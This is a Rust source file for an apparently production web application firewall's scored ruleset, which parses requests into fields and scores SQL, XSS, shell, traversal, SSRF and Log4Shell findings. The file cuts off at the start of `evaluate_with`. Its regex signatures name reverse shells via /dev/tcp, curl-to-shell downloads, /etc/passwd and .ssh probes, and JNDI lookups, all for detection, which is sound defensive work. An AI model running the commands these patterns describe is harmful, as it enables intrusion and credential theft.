//! The managed ruleset, scored: what crate::edge::waf runs for a zone's
//! `waf` setting.
//!
//! A request is taken apart into fields, each with the part it came from:
//! the path, every query argument, the headers (each cookie on its own), and
//! the body as what it is (form fields, multipart parts, the strings of a
//! JSON document, or plain text). Each field is read by detectors that
//! understand the language of an attack, not only by patterns:
//!
//! - SQL is cut into tokens three ways (bare, inside '…', inside "…"), and
//!   what an injection needs is looked for: a quote that ends the string and
//!   goes on as SQL, `UNION SELECT`, a second statement, a tautology, timing
//!   and file functions (sql.rs);
//! - HTML is taken apart into tags and attributes after entities are undone,
//!   and what runs script is looked for (xss.rs);
//! - shell commands are looked for where a value starts a new command, with
//!   quoting tricks undone (shell.rs);
//! - paths are resolved to see how far up they climb and where to; URLs by
//!   the address they point at however it is written; templates, XML
//!   entities, and the oddities of the request itself (signals.rs);
//! - and a few signatures by regular expression (sensitive files, scanners,
//!   Log4Shell, Shellshock).
//!
//! Each finding is worth 20 (certain: nobody sends it by accident), 10
//! (strong) or 5 (weak). In one field, findings of one rule count once (the
//! strongest), several rules add up, findings that show only after a second
//! round of URL decoding count half as much again, and so do findings that
//! fit the argument's name (`cmd=` and command injection, `file=` and path
//! traversal, `url=` and request forgery). The field's points are then
//! weighed by what the field is:
//!
//! - the path, query arguments, headers and form fields count in full;
//! - prose or code (64 bytes or more and a line break, ten words or over 256
//!   bytes: a prompt, a message, a file) counts a quarter, a multi-line form
//!   field half, the content of an uploaded file a quarter;
//! - the strings of an AI conversation (a JSON body shaped like a call to a
//!   model: `messages`, `contents`, `input` or `prompt` with `model`,
//!   `max_tokens` and the like, or an MCP `tools/call`) count a quarter
//!   whatever their length: prompts, tool calls and their output are full of
//!   commands, SQL and markup;
//! - with `waf_relax_authenticated` (off by default), the JSON or text body
//!   of a request with credentials that look real (a token of 20 characters
//!   or more, or a Basic user and password) counts a quarter again.
//!
//! The request's score is that of its worst field, not their sum, plus up to
//! 10 for the request as a whole when that field counts at least half:
//! findings in three arguments or more (+5), a client address that is a
//! known abuser (`threat` 80: +5, 60: +3), and the attacks this node saw from
//! the address in the last minutes (+5 a certain one, at most +10). It is
//! blocked (or logged) at the zone's `waf_sensitivity`: `high` 5, `medium` 10
//! (the default), `low` 20.
//!
//! The rule ids of the old regex ruleset stay (`100001` SQL injection to
//! `100007` Log4Shell), and `100008` (request forgery) to `100011` (protocol
//! anomaly) are new. `waf_exceptions` leave rules out for some hosts, paths
//! and parts.

mod shell;
mod signals;
mod sql;
mod xss;
#[cfg(test)]
mod corpus;

use crate::expr::{url_decode, ReqInfo};
use crate::items::Settings;
use crate::store::StoreError;
use regex::RegexSet;
use serde::{Deserialize, Serialize};
use std::borrow::Cow;
use std::collections::HashMap;
use std::net::IpAddr;
use std::sync::{LazyLock, Mutex};
use std::time::Instant;

/// A finding nobody sends by accident.
const CERTAIN: u32 = 20;
const STRONG: u32 = 10;
const WEAK: u32 = 5;

/// The managed rules: id and description.
pub const RULES: [(&str, &str); 11] = [
    ("100001", "SQL injection"),
    ("100002", "Cross-site scripting"),
    ("100003", "Path traversal / file inclusion"),
    ("100004", "Command injection"),
    ("100005", "Sensitive file probe"),
    ("100006", "Vulnerability scanner"),
    ("100007", "Log4Shell / JNDI injection"),
    ("100008", "Server-side request forgery"),
    ("100009", "Template injection"),
    ("100010", "XML external entity"),
    ("100011", "Protocol anomaly"),
];

/// The values of `waf_sensitivity`, and the score each blocks at.
pub const SENSITIVITIES: [&str; 3] = ["high", "medium", "low"];
/// The parts an exception can name.
pub const PARTS: [&str; 3] = ["uri", "headers", "body"];
pub const MAX_EXCEPTIONS: usize = 64;
/// Fields looked at in one request at most (the rest is not).
const MAX_FIELDS: usize = 100_000;
/// Bytes of one field the detectors read (the signatures read it all).
const DETECT_BYTES: usize = 256 * 1024;

pub fn threshold(sensitivity: &str) -> u32 {
    match sensitivity {
        "high" => WEAK,
        "low" => CERTAIN,
        _ => STRONG,
    }
}

fn description(rule: &str) -> &'static str {
    RULES.iter().find(|(id, _)| *id == rule).map(|(_, d)| *d).unwrap_or("Managed rule")
}

/// What a detector found in a field.
#[derive(Debug, Clone)]
struct Finding {
    rule: &'static str,
    points: u32,
    why: String,
}

// ------------------------------------------------------------- fields ----

/// Where a field came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum Part {
    Path,
    Query,
    Header,
    /// A field of a urlencoded or multipart form (a file's name too).
    Form,
    /// A string of a JSON body, key or value.
    Json,
    /// A body that is neither, or the content of an uploaded file.
    Text,
}

impl Part {
    /// The part as an exception names it.
    pub fn class(self) -> &'static str {
        match self {
            Part::Path | Part::Query => "uri",
            Part::Header => "headers",
            Part::Form | Part::Json | Part::Text => "body",
        }
    }
    fn bit(self) -> u8 {
        1 << self as u8
    }
}

const PATH: u8 = 1 << Part::Path as u8;
const QUERY: u8 = 1 << Part::Query as u8;
const HEADER: u8 = 1 << Part::Header as u8;
const FORM: u8 = 1 << Part::Form as u8;
const JSON: u8 = 1 << Part::Json as u8;
const TEXT: u8 = 1 << Part::Text as u8;
const ARGS: u8 = QUERY | FORM | JSON | TEXT;
const ANY: u8 = PATH | ARGS | HEADER;

struct Field<'a> {
    part: Part,
    name: Cow<'a, str>,
    value: Cow<'a, str>,
    /// Percent of the field's points that count (see the module docs).
    weight: u32,
    /// Look at the value URL-decoded once more as well.
    decode: bool,
    /// An argument, not prose: a line break in it starts a command.
    short: bool,
    /// Why the weight is what it is.
    context: Vec<&'static str>,
}

impl<'a> Field<'a> {
    fn new(part: Part, name: Cow<'a, str>, value: Cow<'a, str>, decode: bool) -> Self {
        let short = !prose(&value);
        Field { part, name, value, weight: 100, decode, short, context: Vec::new() }
    }
    fn weigh(mut self, weight: u32, why: &'static str) -> Self {
        if weight < self.weight {
            self.weight = weight;
            self.context.push(why);
        }
        self
    }
}

/// A model conversation counts a fifth: one certain finding scores 4,
/// under every threshold, so it is shown in the breakdown and blocks only
/// with the rest of the request.
const TALK_WEIGHT: u32 = 20;
const TALK: &str = "an AI conversation: a fifth";

/// Prose: a prompt, a message, a document, code, rather than an argument.
fn prose(s: &str) -> bool {
    s.len() >= 64 && (s.contains('\n') || s.len() > 256 || s.split_whitespace().nth(9).is_some())
}

/// A token that looks like a key rather than a word someone typed: 20
/// characters or more of a token's alphabet, a dozen of them different.
fn token_like(t: &str) -> bool {
    let t = t.trim();
    if !(20..=8192).contains(&t.len()) || !t.bytes().all(|b| b.is_ascii_alphanumeric() || b"-._~+/=:".contains(&b)) {
        return false;
    }
    let mut seen = [false; 128];
    t.bytes().for_each(|b| seen[b as usize] = true);
    seen.iter().filter(|x| **x).count() >= 12
}

/// The request carries credentials that look real: forging one takes more
/// than `Authorization: x`, though no more than making one up.
fn credentials(info: &ReqInfo) -> bool {
    use base64::Engine;
    if ["x-api-key", "x-goog-api-key", "api-key"].iter().any(|h| token_like(info.header(h))) {
        return true;
    }
    let auth = info.header("authorization").trim();
    let (scheme, rest) = auth.split_once(' ').unwrap_or(("", auth));
    match scheme.to_ascii_lowercase().as_str() {
        "basic" => base64::engine::general_purpose::STANDARD
            .decode(rest.trim())
            .ok()
            .and_then(|b| String::from_utf8(b).ok())
            .and_then(|s| s.split_once(':').map(|(u, p)| !u.is_empty() && p.len() >= 6))
            .unwrap_or(false),
        _ => token_like(rest),
    }
}

#[derive(Clone, Copy, PartialEq)]
enum BodyKind {
    Form,
    Multipart,
    Json,
    Text,
    Skip,
}

/// Does it start like something that is no UTF-8 text?
fn is_binary(body: &[u8]) -> bool {
    let head = &body[..body.len().min(4096)];
    head.contains(&0) || std::str::from_utf8(head).is_err_and(|e| e.error_len().is_some())
}

/// How to read a body. What it claims to be is believed only where the
/// content agrees: a "binary" body that is text, or a "JSON" body that is
/// not, is read as what it looks like, since an origin may ignore the type.
/// A form, a multipart form or JSON with bytes in it that are no text (an
/// upload among the fields, one odd byte) is still read: the origin reads the
/// rest of it too.
fn body_kind(content_type: &str, body: &[u8]) -> BodyKind {
    let ct = content_type.to_ascii_lowercase();
    let media = ct.split(';').next().unwrap_or("").trim();
    let head = &body[..body.len().min(4096)];
    let binary = is_binary(body);
    let start = body.iter().find(|b| !b.is_ascii_whitespace());
    match media {
        "application/x-www-form-urlencoded" => return BodyKind::Form,
        "multipart/form-data" => return BodyKind::Multipart,
        m if binary && m.contains("json") && matches!(start, Some(b'{' | b'[' | b'"')) => return BodyKind::Json,
        // (named as text, with a byte in it that is none)
        m if binary && m.starts_with("text/") && !head.contains(&0) => return BodyKind::Text,
        _ if binary => return BodyKind::Skip,
        m if m.contains("json") && matches!(start, Some(b'{' | b'[' | b'"')) => return BodyKind::Json,
        _ => {}
    }
    if matches!(start, Some(b'{') | Some(b'[')) {
        return BodyKind::Json;
    }
    let first = body.split(|&b| b == b'&').next().unwrap_or(&[]);
    if first.contains(&b'=') && !first.iter().any(|b| b.is_ascii_whitespace()) {
        return BodyKind::Form;
    }
    BodyKind::Text
}

/// What can be read of a value with bytes in it that are no text: its runs of
/// at least eight ordinary characters.
fn legible(v: &str) -> String {
    let odd = |c: char| !(c.is_ascii_graphic() || matches!(c, ' ' | '\n' | '\r' | '\t'));
    if !v.contains(odd) {
        return v.to_string();
    }
    v.split(odd).filter(|run| run.len() >= 8).collect::<Vec<_>>().join(" ")
}

fn pairs(s: &str) -> impl Iterator<Item = (String, String)> + '_ {
    s.split('&').filter(|p| !p.is_empty()).map(|p| {
        let (k, v) = p.split_once('=').unwrap_or((p, ""));
        (url_decode(k), url_decode(v))
    })
}

/// A string of a JSON text.
#[derive(Debug, PartialEq)]
struct JsonString {
    /// The key it is under; empty for a key itself.
    key: String,
    /// The key of the top-level object it is under; for a top-level key, itself.
    top: String,
    value: String,
}

/// The strings of a JSON text, keys and values. Lenient: a body cut short
/// (only its start was read), or several documents one after another, give
/// what they hold.
fn json_strings(text: &str) -> Vec<JsonString> {
    let mut out = Vec::new();
    let b = text.as_bytes();
    let mut i = 0;
    let mut key = String::new();
    let mut top = String::new();
    let mut depth = 0usize;
    while i < b.len() && out.len() < MAX_FIELDS {
        if b[i] != b'"' {
            match b[i] {
                b'{' | b'[' => depth += 1,
                b'}' | b']' => {
                    depth = depth.saturating_sub(1);
                    if depth == 0 {
                        top.clear();
                    }
                }
                _ => {}
            }
            i += 1;
            continue;
        }
        i += 1;
        let mut s = String::new();
        let mut run = i;
        while i < b.len() && b[i] != b'"' {
            if b[i] != b'\\' {
                i += 1;
                continue;
            }
            s.push_str(&text[run..i]);
            let Some(&esc) = b.get(i + 1) else { i = b.len(); break };
            i += 2;
            match esc {
                b'n' => s.push('\n'),
                b't' => s.push('\t'),
                b'r' => s.push('\r'),
                b'b' | b'f' => s.push(' '),
                b'u' => {
                    let hex = |at: usize| text.get(at..at + 4).and_then(|h| u32::from_str_radix(h, 16).ok());
                    match hex(i) {
                        Some(hi @ 0xd800..=0xdbff) if text.get(i + 4..i + 6) == Some("\\u") => {
                            let lo = hex(i + 6).unwrap_or(0);
                            let c = 0x10000 + ((hi - 0xd800) << 10) + (lo.wrapping_sub(0xdc00) & 0x3ff);
                            s.push(char::from_u32(c).unwrap_or('\u{fffd}'));
                            i += 10;
                        }
                        Some(c) => {
                            s.push(char::from_u32(c).unwrap_or('\u{fffd}'));
                            i += 4;
                        }
                        None => {}
                    }
                }
                _ if esc.is_ascii() => s.push(esc as char),
                // (a letter of several bytes: no escape there is, but a whole letter)
                _ => {
                    let c = text[i - 1..].chars().next().unwrap_or('\u{fffd}');
                    s.push(c);
                    i += c.len_utf8() - 1;
                }
            }
            run = i;
        }
        s.push_str(text.get(run..i.min(b.len())).unwrap_or(""));
        i += 1;
        let mut j = i;
        while j < b.len() && b[j].is_ascii_whitespace() {
            j += 1;
        }
        if b.get(j) == Some(&b':') {
            if depth == 1 {
                top = s.clone();
            }
            key = s.clone();
            out.push(JsonString { key: String::new(), top: top.clone(), value: s });
        } else {
            out.push(JsonString { key: key.clone(), top: top.clone(), value: s });
        }
    }
    out
}

/// A request body as the origin reads it, for the rules: what
/// `Content-Encoding` says is undone (only so much of it as is looked at),
/// and UTF-16 or UTF-32 becomes UTF-8. `None`: read it as it is.
pub fn readable(content_type: &str, encoding: &str, body: &[u8], limit: usize) -> Option<Vec<u8>> {
    let mut read: Option<Vec<u8>> = None;
    // (what is text as it came is no compressed body, whatever is said of it: many origins ignore the header)
    let encoding = if is_binary(body) { encoding } else { "" };
    // (the last coding named is the outermost; nobody sends more than one)
    for coding in encoding.rsplit(',').map(str::trim).filter(|c| !c.is_empty() && !c.eq_ignore_ascii_case("identity")).take(3) {
        read = Some(super::compress::decode_start(coding, read.as_deref().unwrap_or(body), limit)?);
    }
    let bytes = read.as_deref().unwrap_or(body);
    let media = content_type.split(';').next().unwrap_or("").trim().to_ascii_lowercase();
    if media.contains("json") || media.starts_with("text/") || media.ends_with("xml") || media == "application/x-www-form-urlencoded" {
        if let Some(text) = wide_text(bytes) {
            return Some(text.into_bytes());
        }
    }
    read
}

/// A text of two or four bytes a character: by its byte order mark, or by
/// where the zero bytes of its first characters stand (RFC 4627, section 3).
fn wide_text(b: &[u8]) -> Option<String> {
    let (width, big, skip) = match b {
        [0xff, 0xfe, 0, 0, ..] => (4, false, 4),
        [0, 0, 0xfe, 0xff, ..] => (4, true, 4),
        [0xff, 0xfe, ..] => (2, false, 2),
        [0xfe, 0xff, ..] => (2, true, 2),
        [0, 0, 0, x, ..] if *x != 0 => (4, true, 0),
        [x, 0, 0, 0, ..] if *x != 0 => (4, false, 0),
        [0, x, 0, y, ..] if *x != 0 && *y != 0 => (2, true, 0),
        [x, 0, y, 0, ..] if *x != 0 && *y != 0 => (2, false, 0),
        _ => return None,
    };
    let b = &b[skip..];
    if width == 2 {
        let units = b.chunks_exact(2).map(|c| if big { u16::from_be_bytes([c[0], c[1]]) } else { u16::from_le_bytes([c[0], c[1]]) });
        return Some(char::decode_utf16(units).map(|c| c.unwrap_or('\u{fffd}')).collect());
    }
    let units = b.chunks_exact(4).map(|c| {
        let c = [c[0], c[1], c[2], c[3]];
        if big { u32::from_be_bytes(c) } else { u32::from_le_bytes(c) }
    });
    Some(units.map(|c| char::from_u32(c).unwrap_or('\u{fffd}')).collect())
}

/// The top-level keys whose strings are an AI conversation, when the body is
/// shaped like a call to a model or an MCP tool call.
fn conversation(strings: &[JsonString], path: &str) -> Option<&'static [&'static str]> {
    const TALK: &[&str] = &["messages", "contents", "input", "prompt", "system", "instructions", "tools", "functions", "tool_config", "toolConfig", "systemInstruction", "system_instruction", "examples", "context", "documents", "tool_choice", "metadata"];
    const MCP: &[&str] = &["params"];
    let keys: Vec<&str> = strings.iter().filter(|s| s.key.is_empty() && s.top == s.value).map(|s| s.value.as_str()).collect();
    let has = |k: &str| keys.contains(&k);
    if has("jsonrpc") && strings.iter().any(|s| s.key == "method" && matches!(s.value.as_str(), "tools/call" | "sampling/createMessage" | "prompts/get" | "completion/complete")) {
        return Some(MCP);
    }
    let talk = ["messages", "contents", "input", "prompt"].iter().any(|k| has(k));
    let model = ["model", "max_tokens", "max_completion_tokens", "max_output_tokens", "generationConfig", "generation_config", "temperature", "stream", "tools", "system", "safetySettings", "top_p", "top_k", "stop_sequences", "response_format", "reasoning", "thinking"].iter().any(|k| has(k));
    let endpoint = path.ends_with(":generateContent") || path.ends_with(":streamGenerateContent") || ["/chat/completions", "/completions", "/messages", "/responses", "/embeddings", "/generate", "/chat"].iter().any(|e| path.ends_with(e));
    (talk && (model || endpoint)).then_some(TALK)
}

/// Headers the detectors read (the signatures read them all).
const READ_HEADERS: &[&str] = &["user-agent", "referer", "x-forwarded-for", "x-forwarded-host", "x-real-ip", "forwarded", "x-original-url", "x-rewrite-url", "origin", "true-client-ip", "x-client-ip", "client-ip"];

fn fields<'a>(info: &'a ReqInfo, body: Option<&'a [u8]>, relax: bool) -> (Vec<Field<'a>>, bool) {
    let mut out = Vec::new();
    let mut talk = false;
    out.push(Field::new(Part::Path, Cow::Borrowed(""), Cow::Owned(url_decode(&info.path.replace('+', "%2B"))), true));
    for (k, v) in pairs(&info.query).take(MAX_FIELDS) {
        if !k.is_empty() {
            out.push(Field::new(Part::Query, Cow::Owned(k.clone()), Cow::Owned(k.clone()), true));
        }
        out.push(Field::new(Part::Query, Cow::Owned(k), Cow::Owned(v), true));
    }
    for (k, v) in info.headers.iter().take(256) {
        out.push(Field::new(Part::Header, Cow::Borrowed(k.as_str()), Cow::Borrowed(v.as_str()), false));
        if k == "cookie" {
            for c in v.split(';').take(128) {
                let (n, cv) = c.trim().split_once('=').unwrap_or(("", c.trim()));
                out.push(Field::new(Part::Header, Cow::Owned(format!("cookie {n}")), Cow::Owned(url_decode(cv)), false));
            }
        }
    }
    let Some(body) = body.filter(|b| !b.is_empty()) else { return (out, talk) };
    let content_type = info.header("content-type");
    let kind = body_kind(content_type, body);
    if kind == BodyKind::Skip {
        return (out, talk);
    }
    let text = String::from_utf8_lossy(body);
    let noise = is_binary(body);
    // the JSON or text body of a call with credentials that look real counts a quarter again
    let api = relax && matches!(kind, BodyKind::Json | BodyKind::Text) && credentials(info);
    let keyed = |f: Field<'a>| if api { let w = f.weight / 4; f.weigh(w, "API credentials: a quarter of that") } else { f };
    let prosy = |f: Field<'a>, w: u32, why: &'static str| if f.short { f } else { f.weigh(w, why) };
    match kind {
        BodyKind::Form => {
            // (a file sent as a form, as curl does unless told otherwise: what stands where a
            // field's name would is no name an application asks for)
            let named = |k: &str| !noise || k.bytes().all(|b| b.is_ascii_graphic());
            for (k, v) in pairs(&text).filter(|(k, _)| named(k)).take(MAX_FIELDS) {
                let v = if noise { legible(&v) } else { v };
                if !k.is_empty() {
                    out.push(Field::new(Part::Form, Cow::Owned(k.clone()), Cow::Owned(k.clone()), true));
                }
                let multi = v.contains('\n');
                let f = Field::new(Part::Form, Cow::Owned(k), Cow::Owned(v), true);
                out.push(if multi { prosy(f, 50, "a multi-line form field: half") } else { f });
            }
        }
        BodyKind::Multipart => {
            let parts = multipart(content_type, &text);
            if parts.is_empty() {
                // no parts by its boundary: the whole body as text
                let f = Field::new(Part::Text, Cow::Borrowed(""), Cow::Owned(text.to_string()), false);
                out.push(prosy(f, 25, "prose or code: a quarter"));
            }
            for (name, file, content) in parts {
                if !file.is_empty() {
                    out.push(Field::new(Part::Form, Cow::Owned(name.clone()), Cow::Owned(file), false));
                    // (a picture, an archive: nothing in it to read)
                    if content.chars().take(4096).any(|c| c == '\0' || c == '\u{fffd}') {
                        continue;
                    }
                    out.push(Field::new(Part::Text, Cow::Owned(name), Cow::Owned(content.to_string()), false).weigh(25, "an uploaded file: a quarter"));
                } else {
                    let multi = content.contains('\n');
                    let f = Field::new(Part::Form, Cow::Owned(name), Cow::Owned(content.to_string()), false);
                    out.push(if multi { prosy(f, 50, "a multi-line form field: half") } else { f });
                }
            }
        }
        BodyKind::Json => {
            let strings = json_strings(&text);
            let tops = conversation(&strings, &info.path);
            talk = tops.is_some();
            for mut s in strings {
                if noise {
                    s.value = legible(&s.value);
                }
                let in_talk = !s.key.is_empty() && tops.is_some_and(|t| t.contains(&s.top.as_str()));
                let decode = s.value.contains('%');
                let mut f = Field::new(Part::Json, Cow::Owned(s.key), Cow::Owned(s.value), decode);
                f = prosy(f, 25, "prose or code: a quarter");
                if in_talk {
                    f = f.weigh(TALK_WEIGHT, TALK);
                }
                out.push(keyed(f));
            }
        }
        BodyKind::Text => {
            let decode = !body.contains(&b'\n');
            let f = Field::new(Part::Text, Cow::Borrowed(""), Cow::Owned(if noise { legible(&text) } else { text.into_owned() }), decode);
            out.push(keyed(prosy(f, 25, "prose or code: a quarter")));
        }
        BodyKind::Skip => {}
    }
    (out, talk)
}

/// The parts of a multipart body: (field name, file name, content).
fn multipart<'a>(content_type: &str, text: &'a str) -> Vec<(String, String, &'a str)> {
    let Some(boundary) = content_type.split(';').filter_map(|p| p.trim().strip_prefix("boundary=")).next() else { return Vec::new() };
    let delim = format!("--{}", boundary.trim_matches('"'));
    let mut out = Vec::new();
    for part in text.split(delim.as_str()).skip(1) {
        let Some((head, content)) = part.split_once("\r\n\r\n").or_else(|| part.split_once("\n\n")) else { continue };
        let content = content.strip_suffix("\r\n").or_else(|| content.strip_suffix('\n')).unwrap_or(content);
        let disposition = head.lines().find(|l| l.to_ascii_lowercase().starts_with("content-disposition")).unwrap_or("");
        let param = |name: &str| {
            disposition.split(';').find_map(|p| p.trim().strip_prefix(name).and_then(|v| v.strip_prefix('='))).map(|v| v.trim_matches('"').to_string()).unwrap_or_default()
        };
        out.push((param("name"), param("filename"), content));
        if out.len() >= MAX_FIELDS {
            break;
        }
    }
    out
}

/// The rules an argument's name makes likelier: `cmd=` a command, `file=` a
/// path, `url=` a request forgery, `id=` SQL, `template=` a template.
fn hints(name: &str) -> &'static [&'static str] {
    let n = name.strip_prefix("cookie ").unwrap_or(name).to_ascii_lowercase();
    let n = n.rsplit(['.', '[', ']']).find(|s| !s.is_empty()).unwrap_or(&n).trim_start_matches('_');
    match n {
        "cmd" | "command" | "exec" | "execute" | "shell" | "run" | "ping" | "ip" | "host" | "hostname" | "daemon" | "proc" | "process" | "cli" => &["100004"],
        "file" | "filename" | "file_name" | "filepath" | "file_path" | "path" | "page" | "include" | "inc" | "doc" | "document" | "folder" | "dir" | "directory" | "root" | "load" | "read" | "download" | "lang" | "locale" | "conf" | "config" | "log" | "pg" => &["100003"],
        "template" | "tpl" | "layout" | "view" | "theme" => &["100003", "100009"],
        "url" | "uri" | "link" | "href" | "src" | "source" | "dest" | "destination" | "callback" | "callback_url" | "webhook" | "webhook_url" | "endpoint" | "proxy" | "feed" | "image_url" | "imageurl" | "avatar_url" | "fetch" | "target" | "site" | "domain" | "u" => &["100008"],
        "id" | "uid" | "user_id" | "userid" | "pid" | "cat" | "category" | "sort" | "order" | "orderby" | "order_by" | "sortby" | "sort_by" | "column" | "col" | "where" | "filter" | "table" | "limit" | "offset" | "group" | "groupby" | "item" | "product" | "row" => &["100001"],
        n if n.ends_with("_id") => &["100001"],
        _ => &[],
    }
}

// --------------------------------------------------------- signatures ----

struct Sig {
    rule: &'static str,
    points: u32,
    parts: u8,
    pattern: &'static str,
    why: &'static str,
}

static SIGS: LazyLock<Vec<Sig>> = LazyLock::new(|| {
    let s = |rule, points, parts, pattern, why| Sig { rule, points, parts, pattern, why };
    vec![
        s("100002", STRONG, ARGS | PATH, r"javascript\s*:[\s\S]{0,40}\b(alert|prompt|confirm|eval|fetch|atob|document\.|window\.|location)", "a javascript: URL with code"),
        s("100003", CERTAIN, ARGS | PATH, r"\.\.[/\\][\s\S]{0,200}\b(etc[/\\](passwd|shadow)|win\.ini|boot\.ini|proc[/\\]self[/\\])", "climbs up to a sensitive file"),
        s("100003", STRONG, ARGS | PATH, r"/etc/(passwd|shadow)\b|/proc/self/(environ|cmdline|fd|maps|mem)\b|\\windows\\(system32|win\.ini)", "names a sensitive system file"),
        s("100003", STRONG, ARGS | PATH, r"\b(php://(filter|input)|expect://|phar://)", "a PHP stream wrapper"),
        s("100003", WEAK, ARGS | PATH, r"/etc/hosts\b|/proc/self/|\bc:\\windows\\|\b(zip|glob|data)://|\bfile:///", "names a system file or a stream"),
        s("100004", CERTAIN, ARGS | PATH, r"/dev/(tcp|udp)/|\b(curl|wget)\b[^\n|]{0,160}\|\s*(ba|z)?sh\b", "a reverse shell or a download run by a shell"),
        s("100004", CERTAIN, ANY, r"\(\s*\)\s*\{\s*:?\s*;?\s*\}\s*;", "Shellshock (a function definition in a variable)"),
        s("100004", WEAK, ARGS | PATH, r"/bin/(ba|z|da)?sh\b|\bcmd(\.exe)?\s+/c\b|\bcmd\.exe\b|\bpowershell(\.exe)?\s+-(enc|e|c|nop|w)\b", "names a shell"),
        // 100005 sensitive file probe
        s("100005", CERTAIN, PATH, r"/\.env(\.[\w-]+)?$|/\.git/|/\.aws/|/\.ssh/|/id_(rsa|ed25519|ecdsa)\b|/\.htpasswd|/wp-config\.php", "asks for a secrets file"),
        s("100005", STRONG, PATH, r"/\.svn/|/\.hg/|/\.ds_store|/web\.config$|\.(bak|sql|swp)$|/phpinfo\.php$|/server-status$|/\.vscode/sftp\.json|/\.docker/config\.json|/actuator/(env|heapdump)$", "asks for a backup, a config or a status page"),
        // 100006 vulnerability scanner
        s("100006", CERTAIN, HEADER, r"sqlmap|nikto|nessus|acunetix|masscan|zgrab|nuclei|dirbuster|gobuster|wpscan|havij|openvas|w3af|ffuf|feroxbuster|dirsearch|wfuzz|commix|xsstrike|arachni|skipfish|jaeles|zmeu|netsparker|appscan|burp\s?suite|qualys|nmap scripting engine|fimap|whatweb|joomscan|droopescan", "a scanner's User-Agent"),
        // 100007 Log4Shell / JNDI injection
        s("100007", CERTAIN, ANY, r"\$\{\s*jndi\s*:", "a JNDI lookup"),
        s("100007", STRONG, ANY, r"\$\{\s*(\$\{|::-|(lower|upper|env|sys|date|base64|main|java|k8s|docker|log4j|spring|web|ctx)\s*:)", "a Log4j lookup"),
    ]
});

static SET: LazyLock<RegexSet> = LazyLock::new(|| RegexSet::new(SIGS.iter().map(|s| format!("(?i){}", s.pattern))).expect("managed signatures"));

/// Scanner names only count in the User-Agent.
fn applies(sig: &Sig, field: &Field) -> bool {
    sig.parts & field.part.bit() != 0 && (sig.rule != "100006" || field.name == "user-agent")
}

/// The findings of header values already read (see [`evaluate_with`]).
mod memo {
    use super::{Field, Finding, Part};
    use std::collections::HashMap;
    use std::hash::{BuildHasher, RandomState};
    use std::sync::{Arc, LazyLock, Mutex};

    /// Values longer than this are read every time.
    const MAX_VALUE: usize = 1024;
    const SHARDS: usize = 16;
    /// Entries per shard; a full shard starts over.
    const PER_SHARD: usize = 256;

    /// By the hash of name and value; the name and value kept, to tell a
    /// collision from the same header.
    type Shard = Mutex<HashMap<u64, (String, String, Arc<Vec<Finding>>)>>;
    static MEMO: LazyLock<(RandomState, Vec<Shard>)> = LazyLock::new(|| (RandomState::new(), (0..SHARDS).map(|_| Mutex::default()).collect()));

    /// A field whose findings depend on its name and value alone: a header
    /// (never URL-decoded, never part of a conversation), not too long.
    pub(super) fn takes(field: &Field) -> bool {
        field.part == Part::Header && !field.decode && field.context.is_empty() && field.value.len() <= MAX_VALUE
    }

    fn slot(name: &str, value: &str) -> (u64, &'static Shard) {
        let (hasher, shards) = &*MEMO;
        let h = hasher.hash_one((name, value));
        (h, &shards[h as usize % SHARDS])
    }

    pub(super) fn get(name: &str, value: &str) -> Option<Arc<Vec<Finding>>> {
        let (h, shard) = slot(name, value);
        let shard = shard.lock().unwrap();
        shard.get(&h).filter(|(n, v, _)| n == name && v == value).map(|(_, _, f)| f.clone())
    }

    pub(super) fn put(name: &str, value: &str, found: Vec<Finding>) {
        let (h, shard) = slot(name, value);
        let mut shard = shard.lock().unwrap();
        if shard.len() >= PER_SHARD {
            shard.clear();
        }
        shard.insert(h, (name.to_string(), value.to_string(), Arc::new(found)));
    }
}

/// What the detectors make of a value.
fn detect(field: &Field, value: &str, hints: &[&str]) -> Vec<Finding> {
    let mut out = Vec::new();
    if field.part == Part::Header && !(READ_HEADERS.contains(&field.name.as_ref()) || field.name.starts_with("cookie ")) {
        return out;
    }
    let value = &value[..value.char_indices().map(|(i, _)| i).find(|&i| i >= DETECT_BYTES).unwrap_or(value.len())];
    out.extend(sql::detect(value));
    out.extend(xss::detect(value));
    out.extend(shell::detect(value, field.short));
    out.extend(signals::traversal(value));
    out.extend(signals::templates(value));
    out.extend(signals::log4j(value));
    out.extend(signals::ssrf(value, hints.contains(&"100008")));
    if matches!(field.part, Part::Form | Part::Json | Part::Text) {
        out.extend(signals::xml(value));
    }
    out
}

// ------------------------------------------------------------ scoring ----

/// One field's findings.
#[derive(Debug, Clone, Serialize)]
pub struct FieldScore {
    pub part: Part,
    /// The argument, header or JSON key; empty for the path and a whole body.
    pub name: String,
    /// The rules found, each with its points before weighing.
    pub rules: Vec<(String, u32)>,
    /// Why, rule by rule, in the order of `rules`.
    pub why: Vec<String>,
    /// Percent of the points that count.
    pub weight: u32,
    /// Why the weight is what it is, and what else changed the points.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub context: Vec<String>,
    pub score: u32,
    /// Rules an exception left out here.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub excepted: Vec<String>,
}

impl FieldScore {
    fn top(&self) -> Option<(&str, &str)> {
        let i = (0..self.rules.len()).max_by_key(|&i| (self.rules[i].1, std::cmp::Reverse(i)))?;
        Some((self.rules[i].0.as_str(), self.why.get(i).map(|w| w.as_str()).unwrap_or("")))
    }
}

#[derive(Debug, Clone, Serialize)]
pub struct Evaluation {
    /// The score of the worst field plus `bonus` (0: nothing found).
    pub score: u32,
    /// The score the zone blocks at.
    pub threshold: u32,
    pub sensitivity: String,
    /// The body was weighed down as an API call with credentials (see the module docs).
    pub relaxed: bool,
    /// The body was read as an AI conversation.
    pub conversation: bool,
    /// Points for the request as a whole (at most 10), and why.
    pub bonus: u32,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub signals: Vec<String>,
    /// Fields with findings, worst first (at most 20).
    pub fields: Vec<FieldScore>,
}

impl Evaluation {
    pub fn top(&self) -> Option<&FieldScore> {
        self.fields.first().filter(|f| f.score > 0)
    }
    pub fn hit(&self) -> bool {
        self.score >= self.threshold && self.top().is_some()
    }
}

/// What the managed ruleset makes of a request (`waf` not looked at).
pub fn evaluate(info: &ReqInfo, body: Option<&[u8]>, settings: &Settings) -> Evaluation {
    evaluate_with(info, body, settings, 0)
}

/// As `evaluate`, with what this node remembers of the client's recent
/// attacks (`recent`).
pub fn evaluate_with(info: &ReqInfo, body: Option<&[u8]>, settings: &Settings, recent: u32) -> Evaluation {
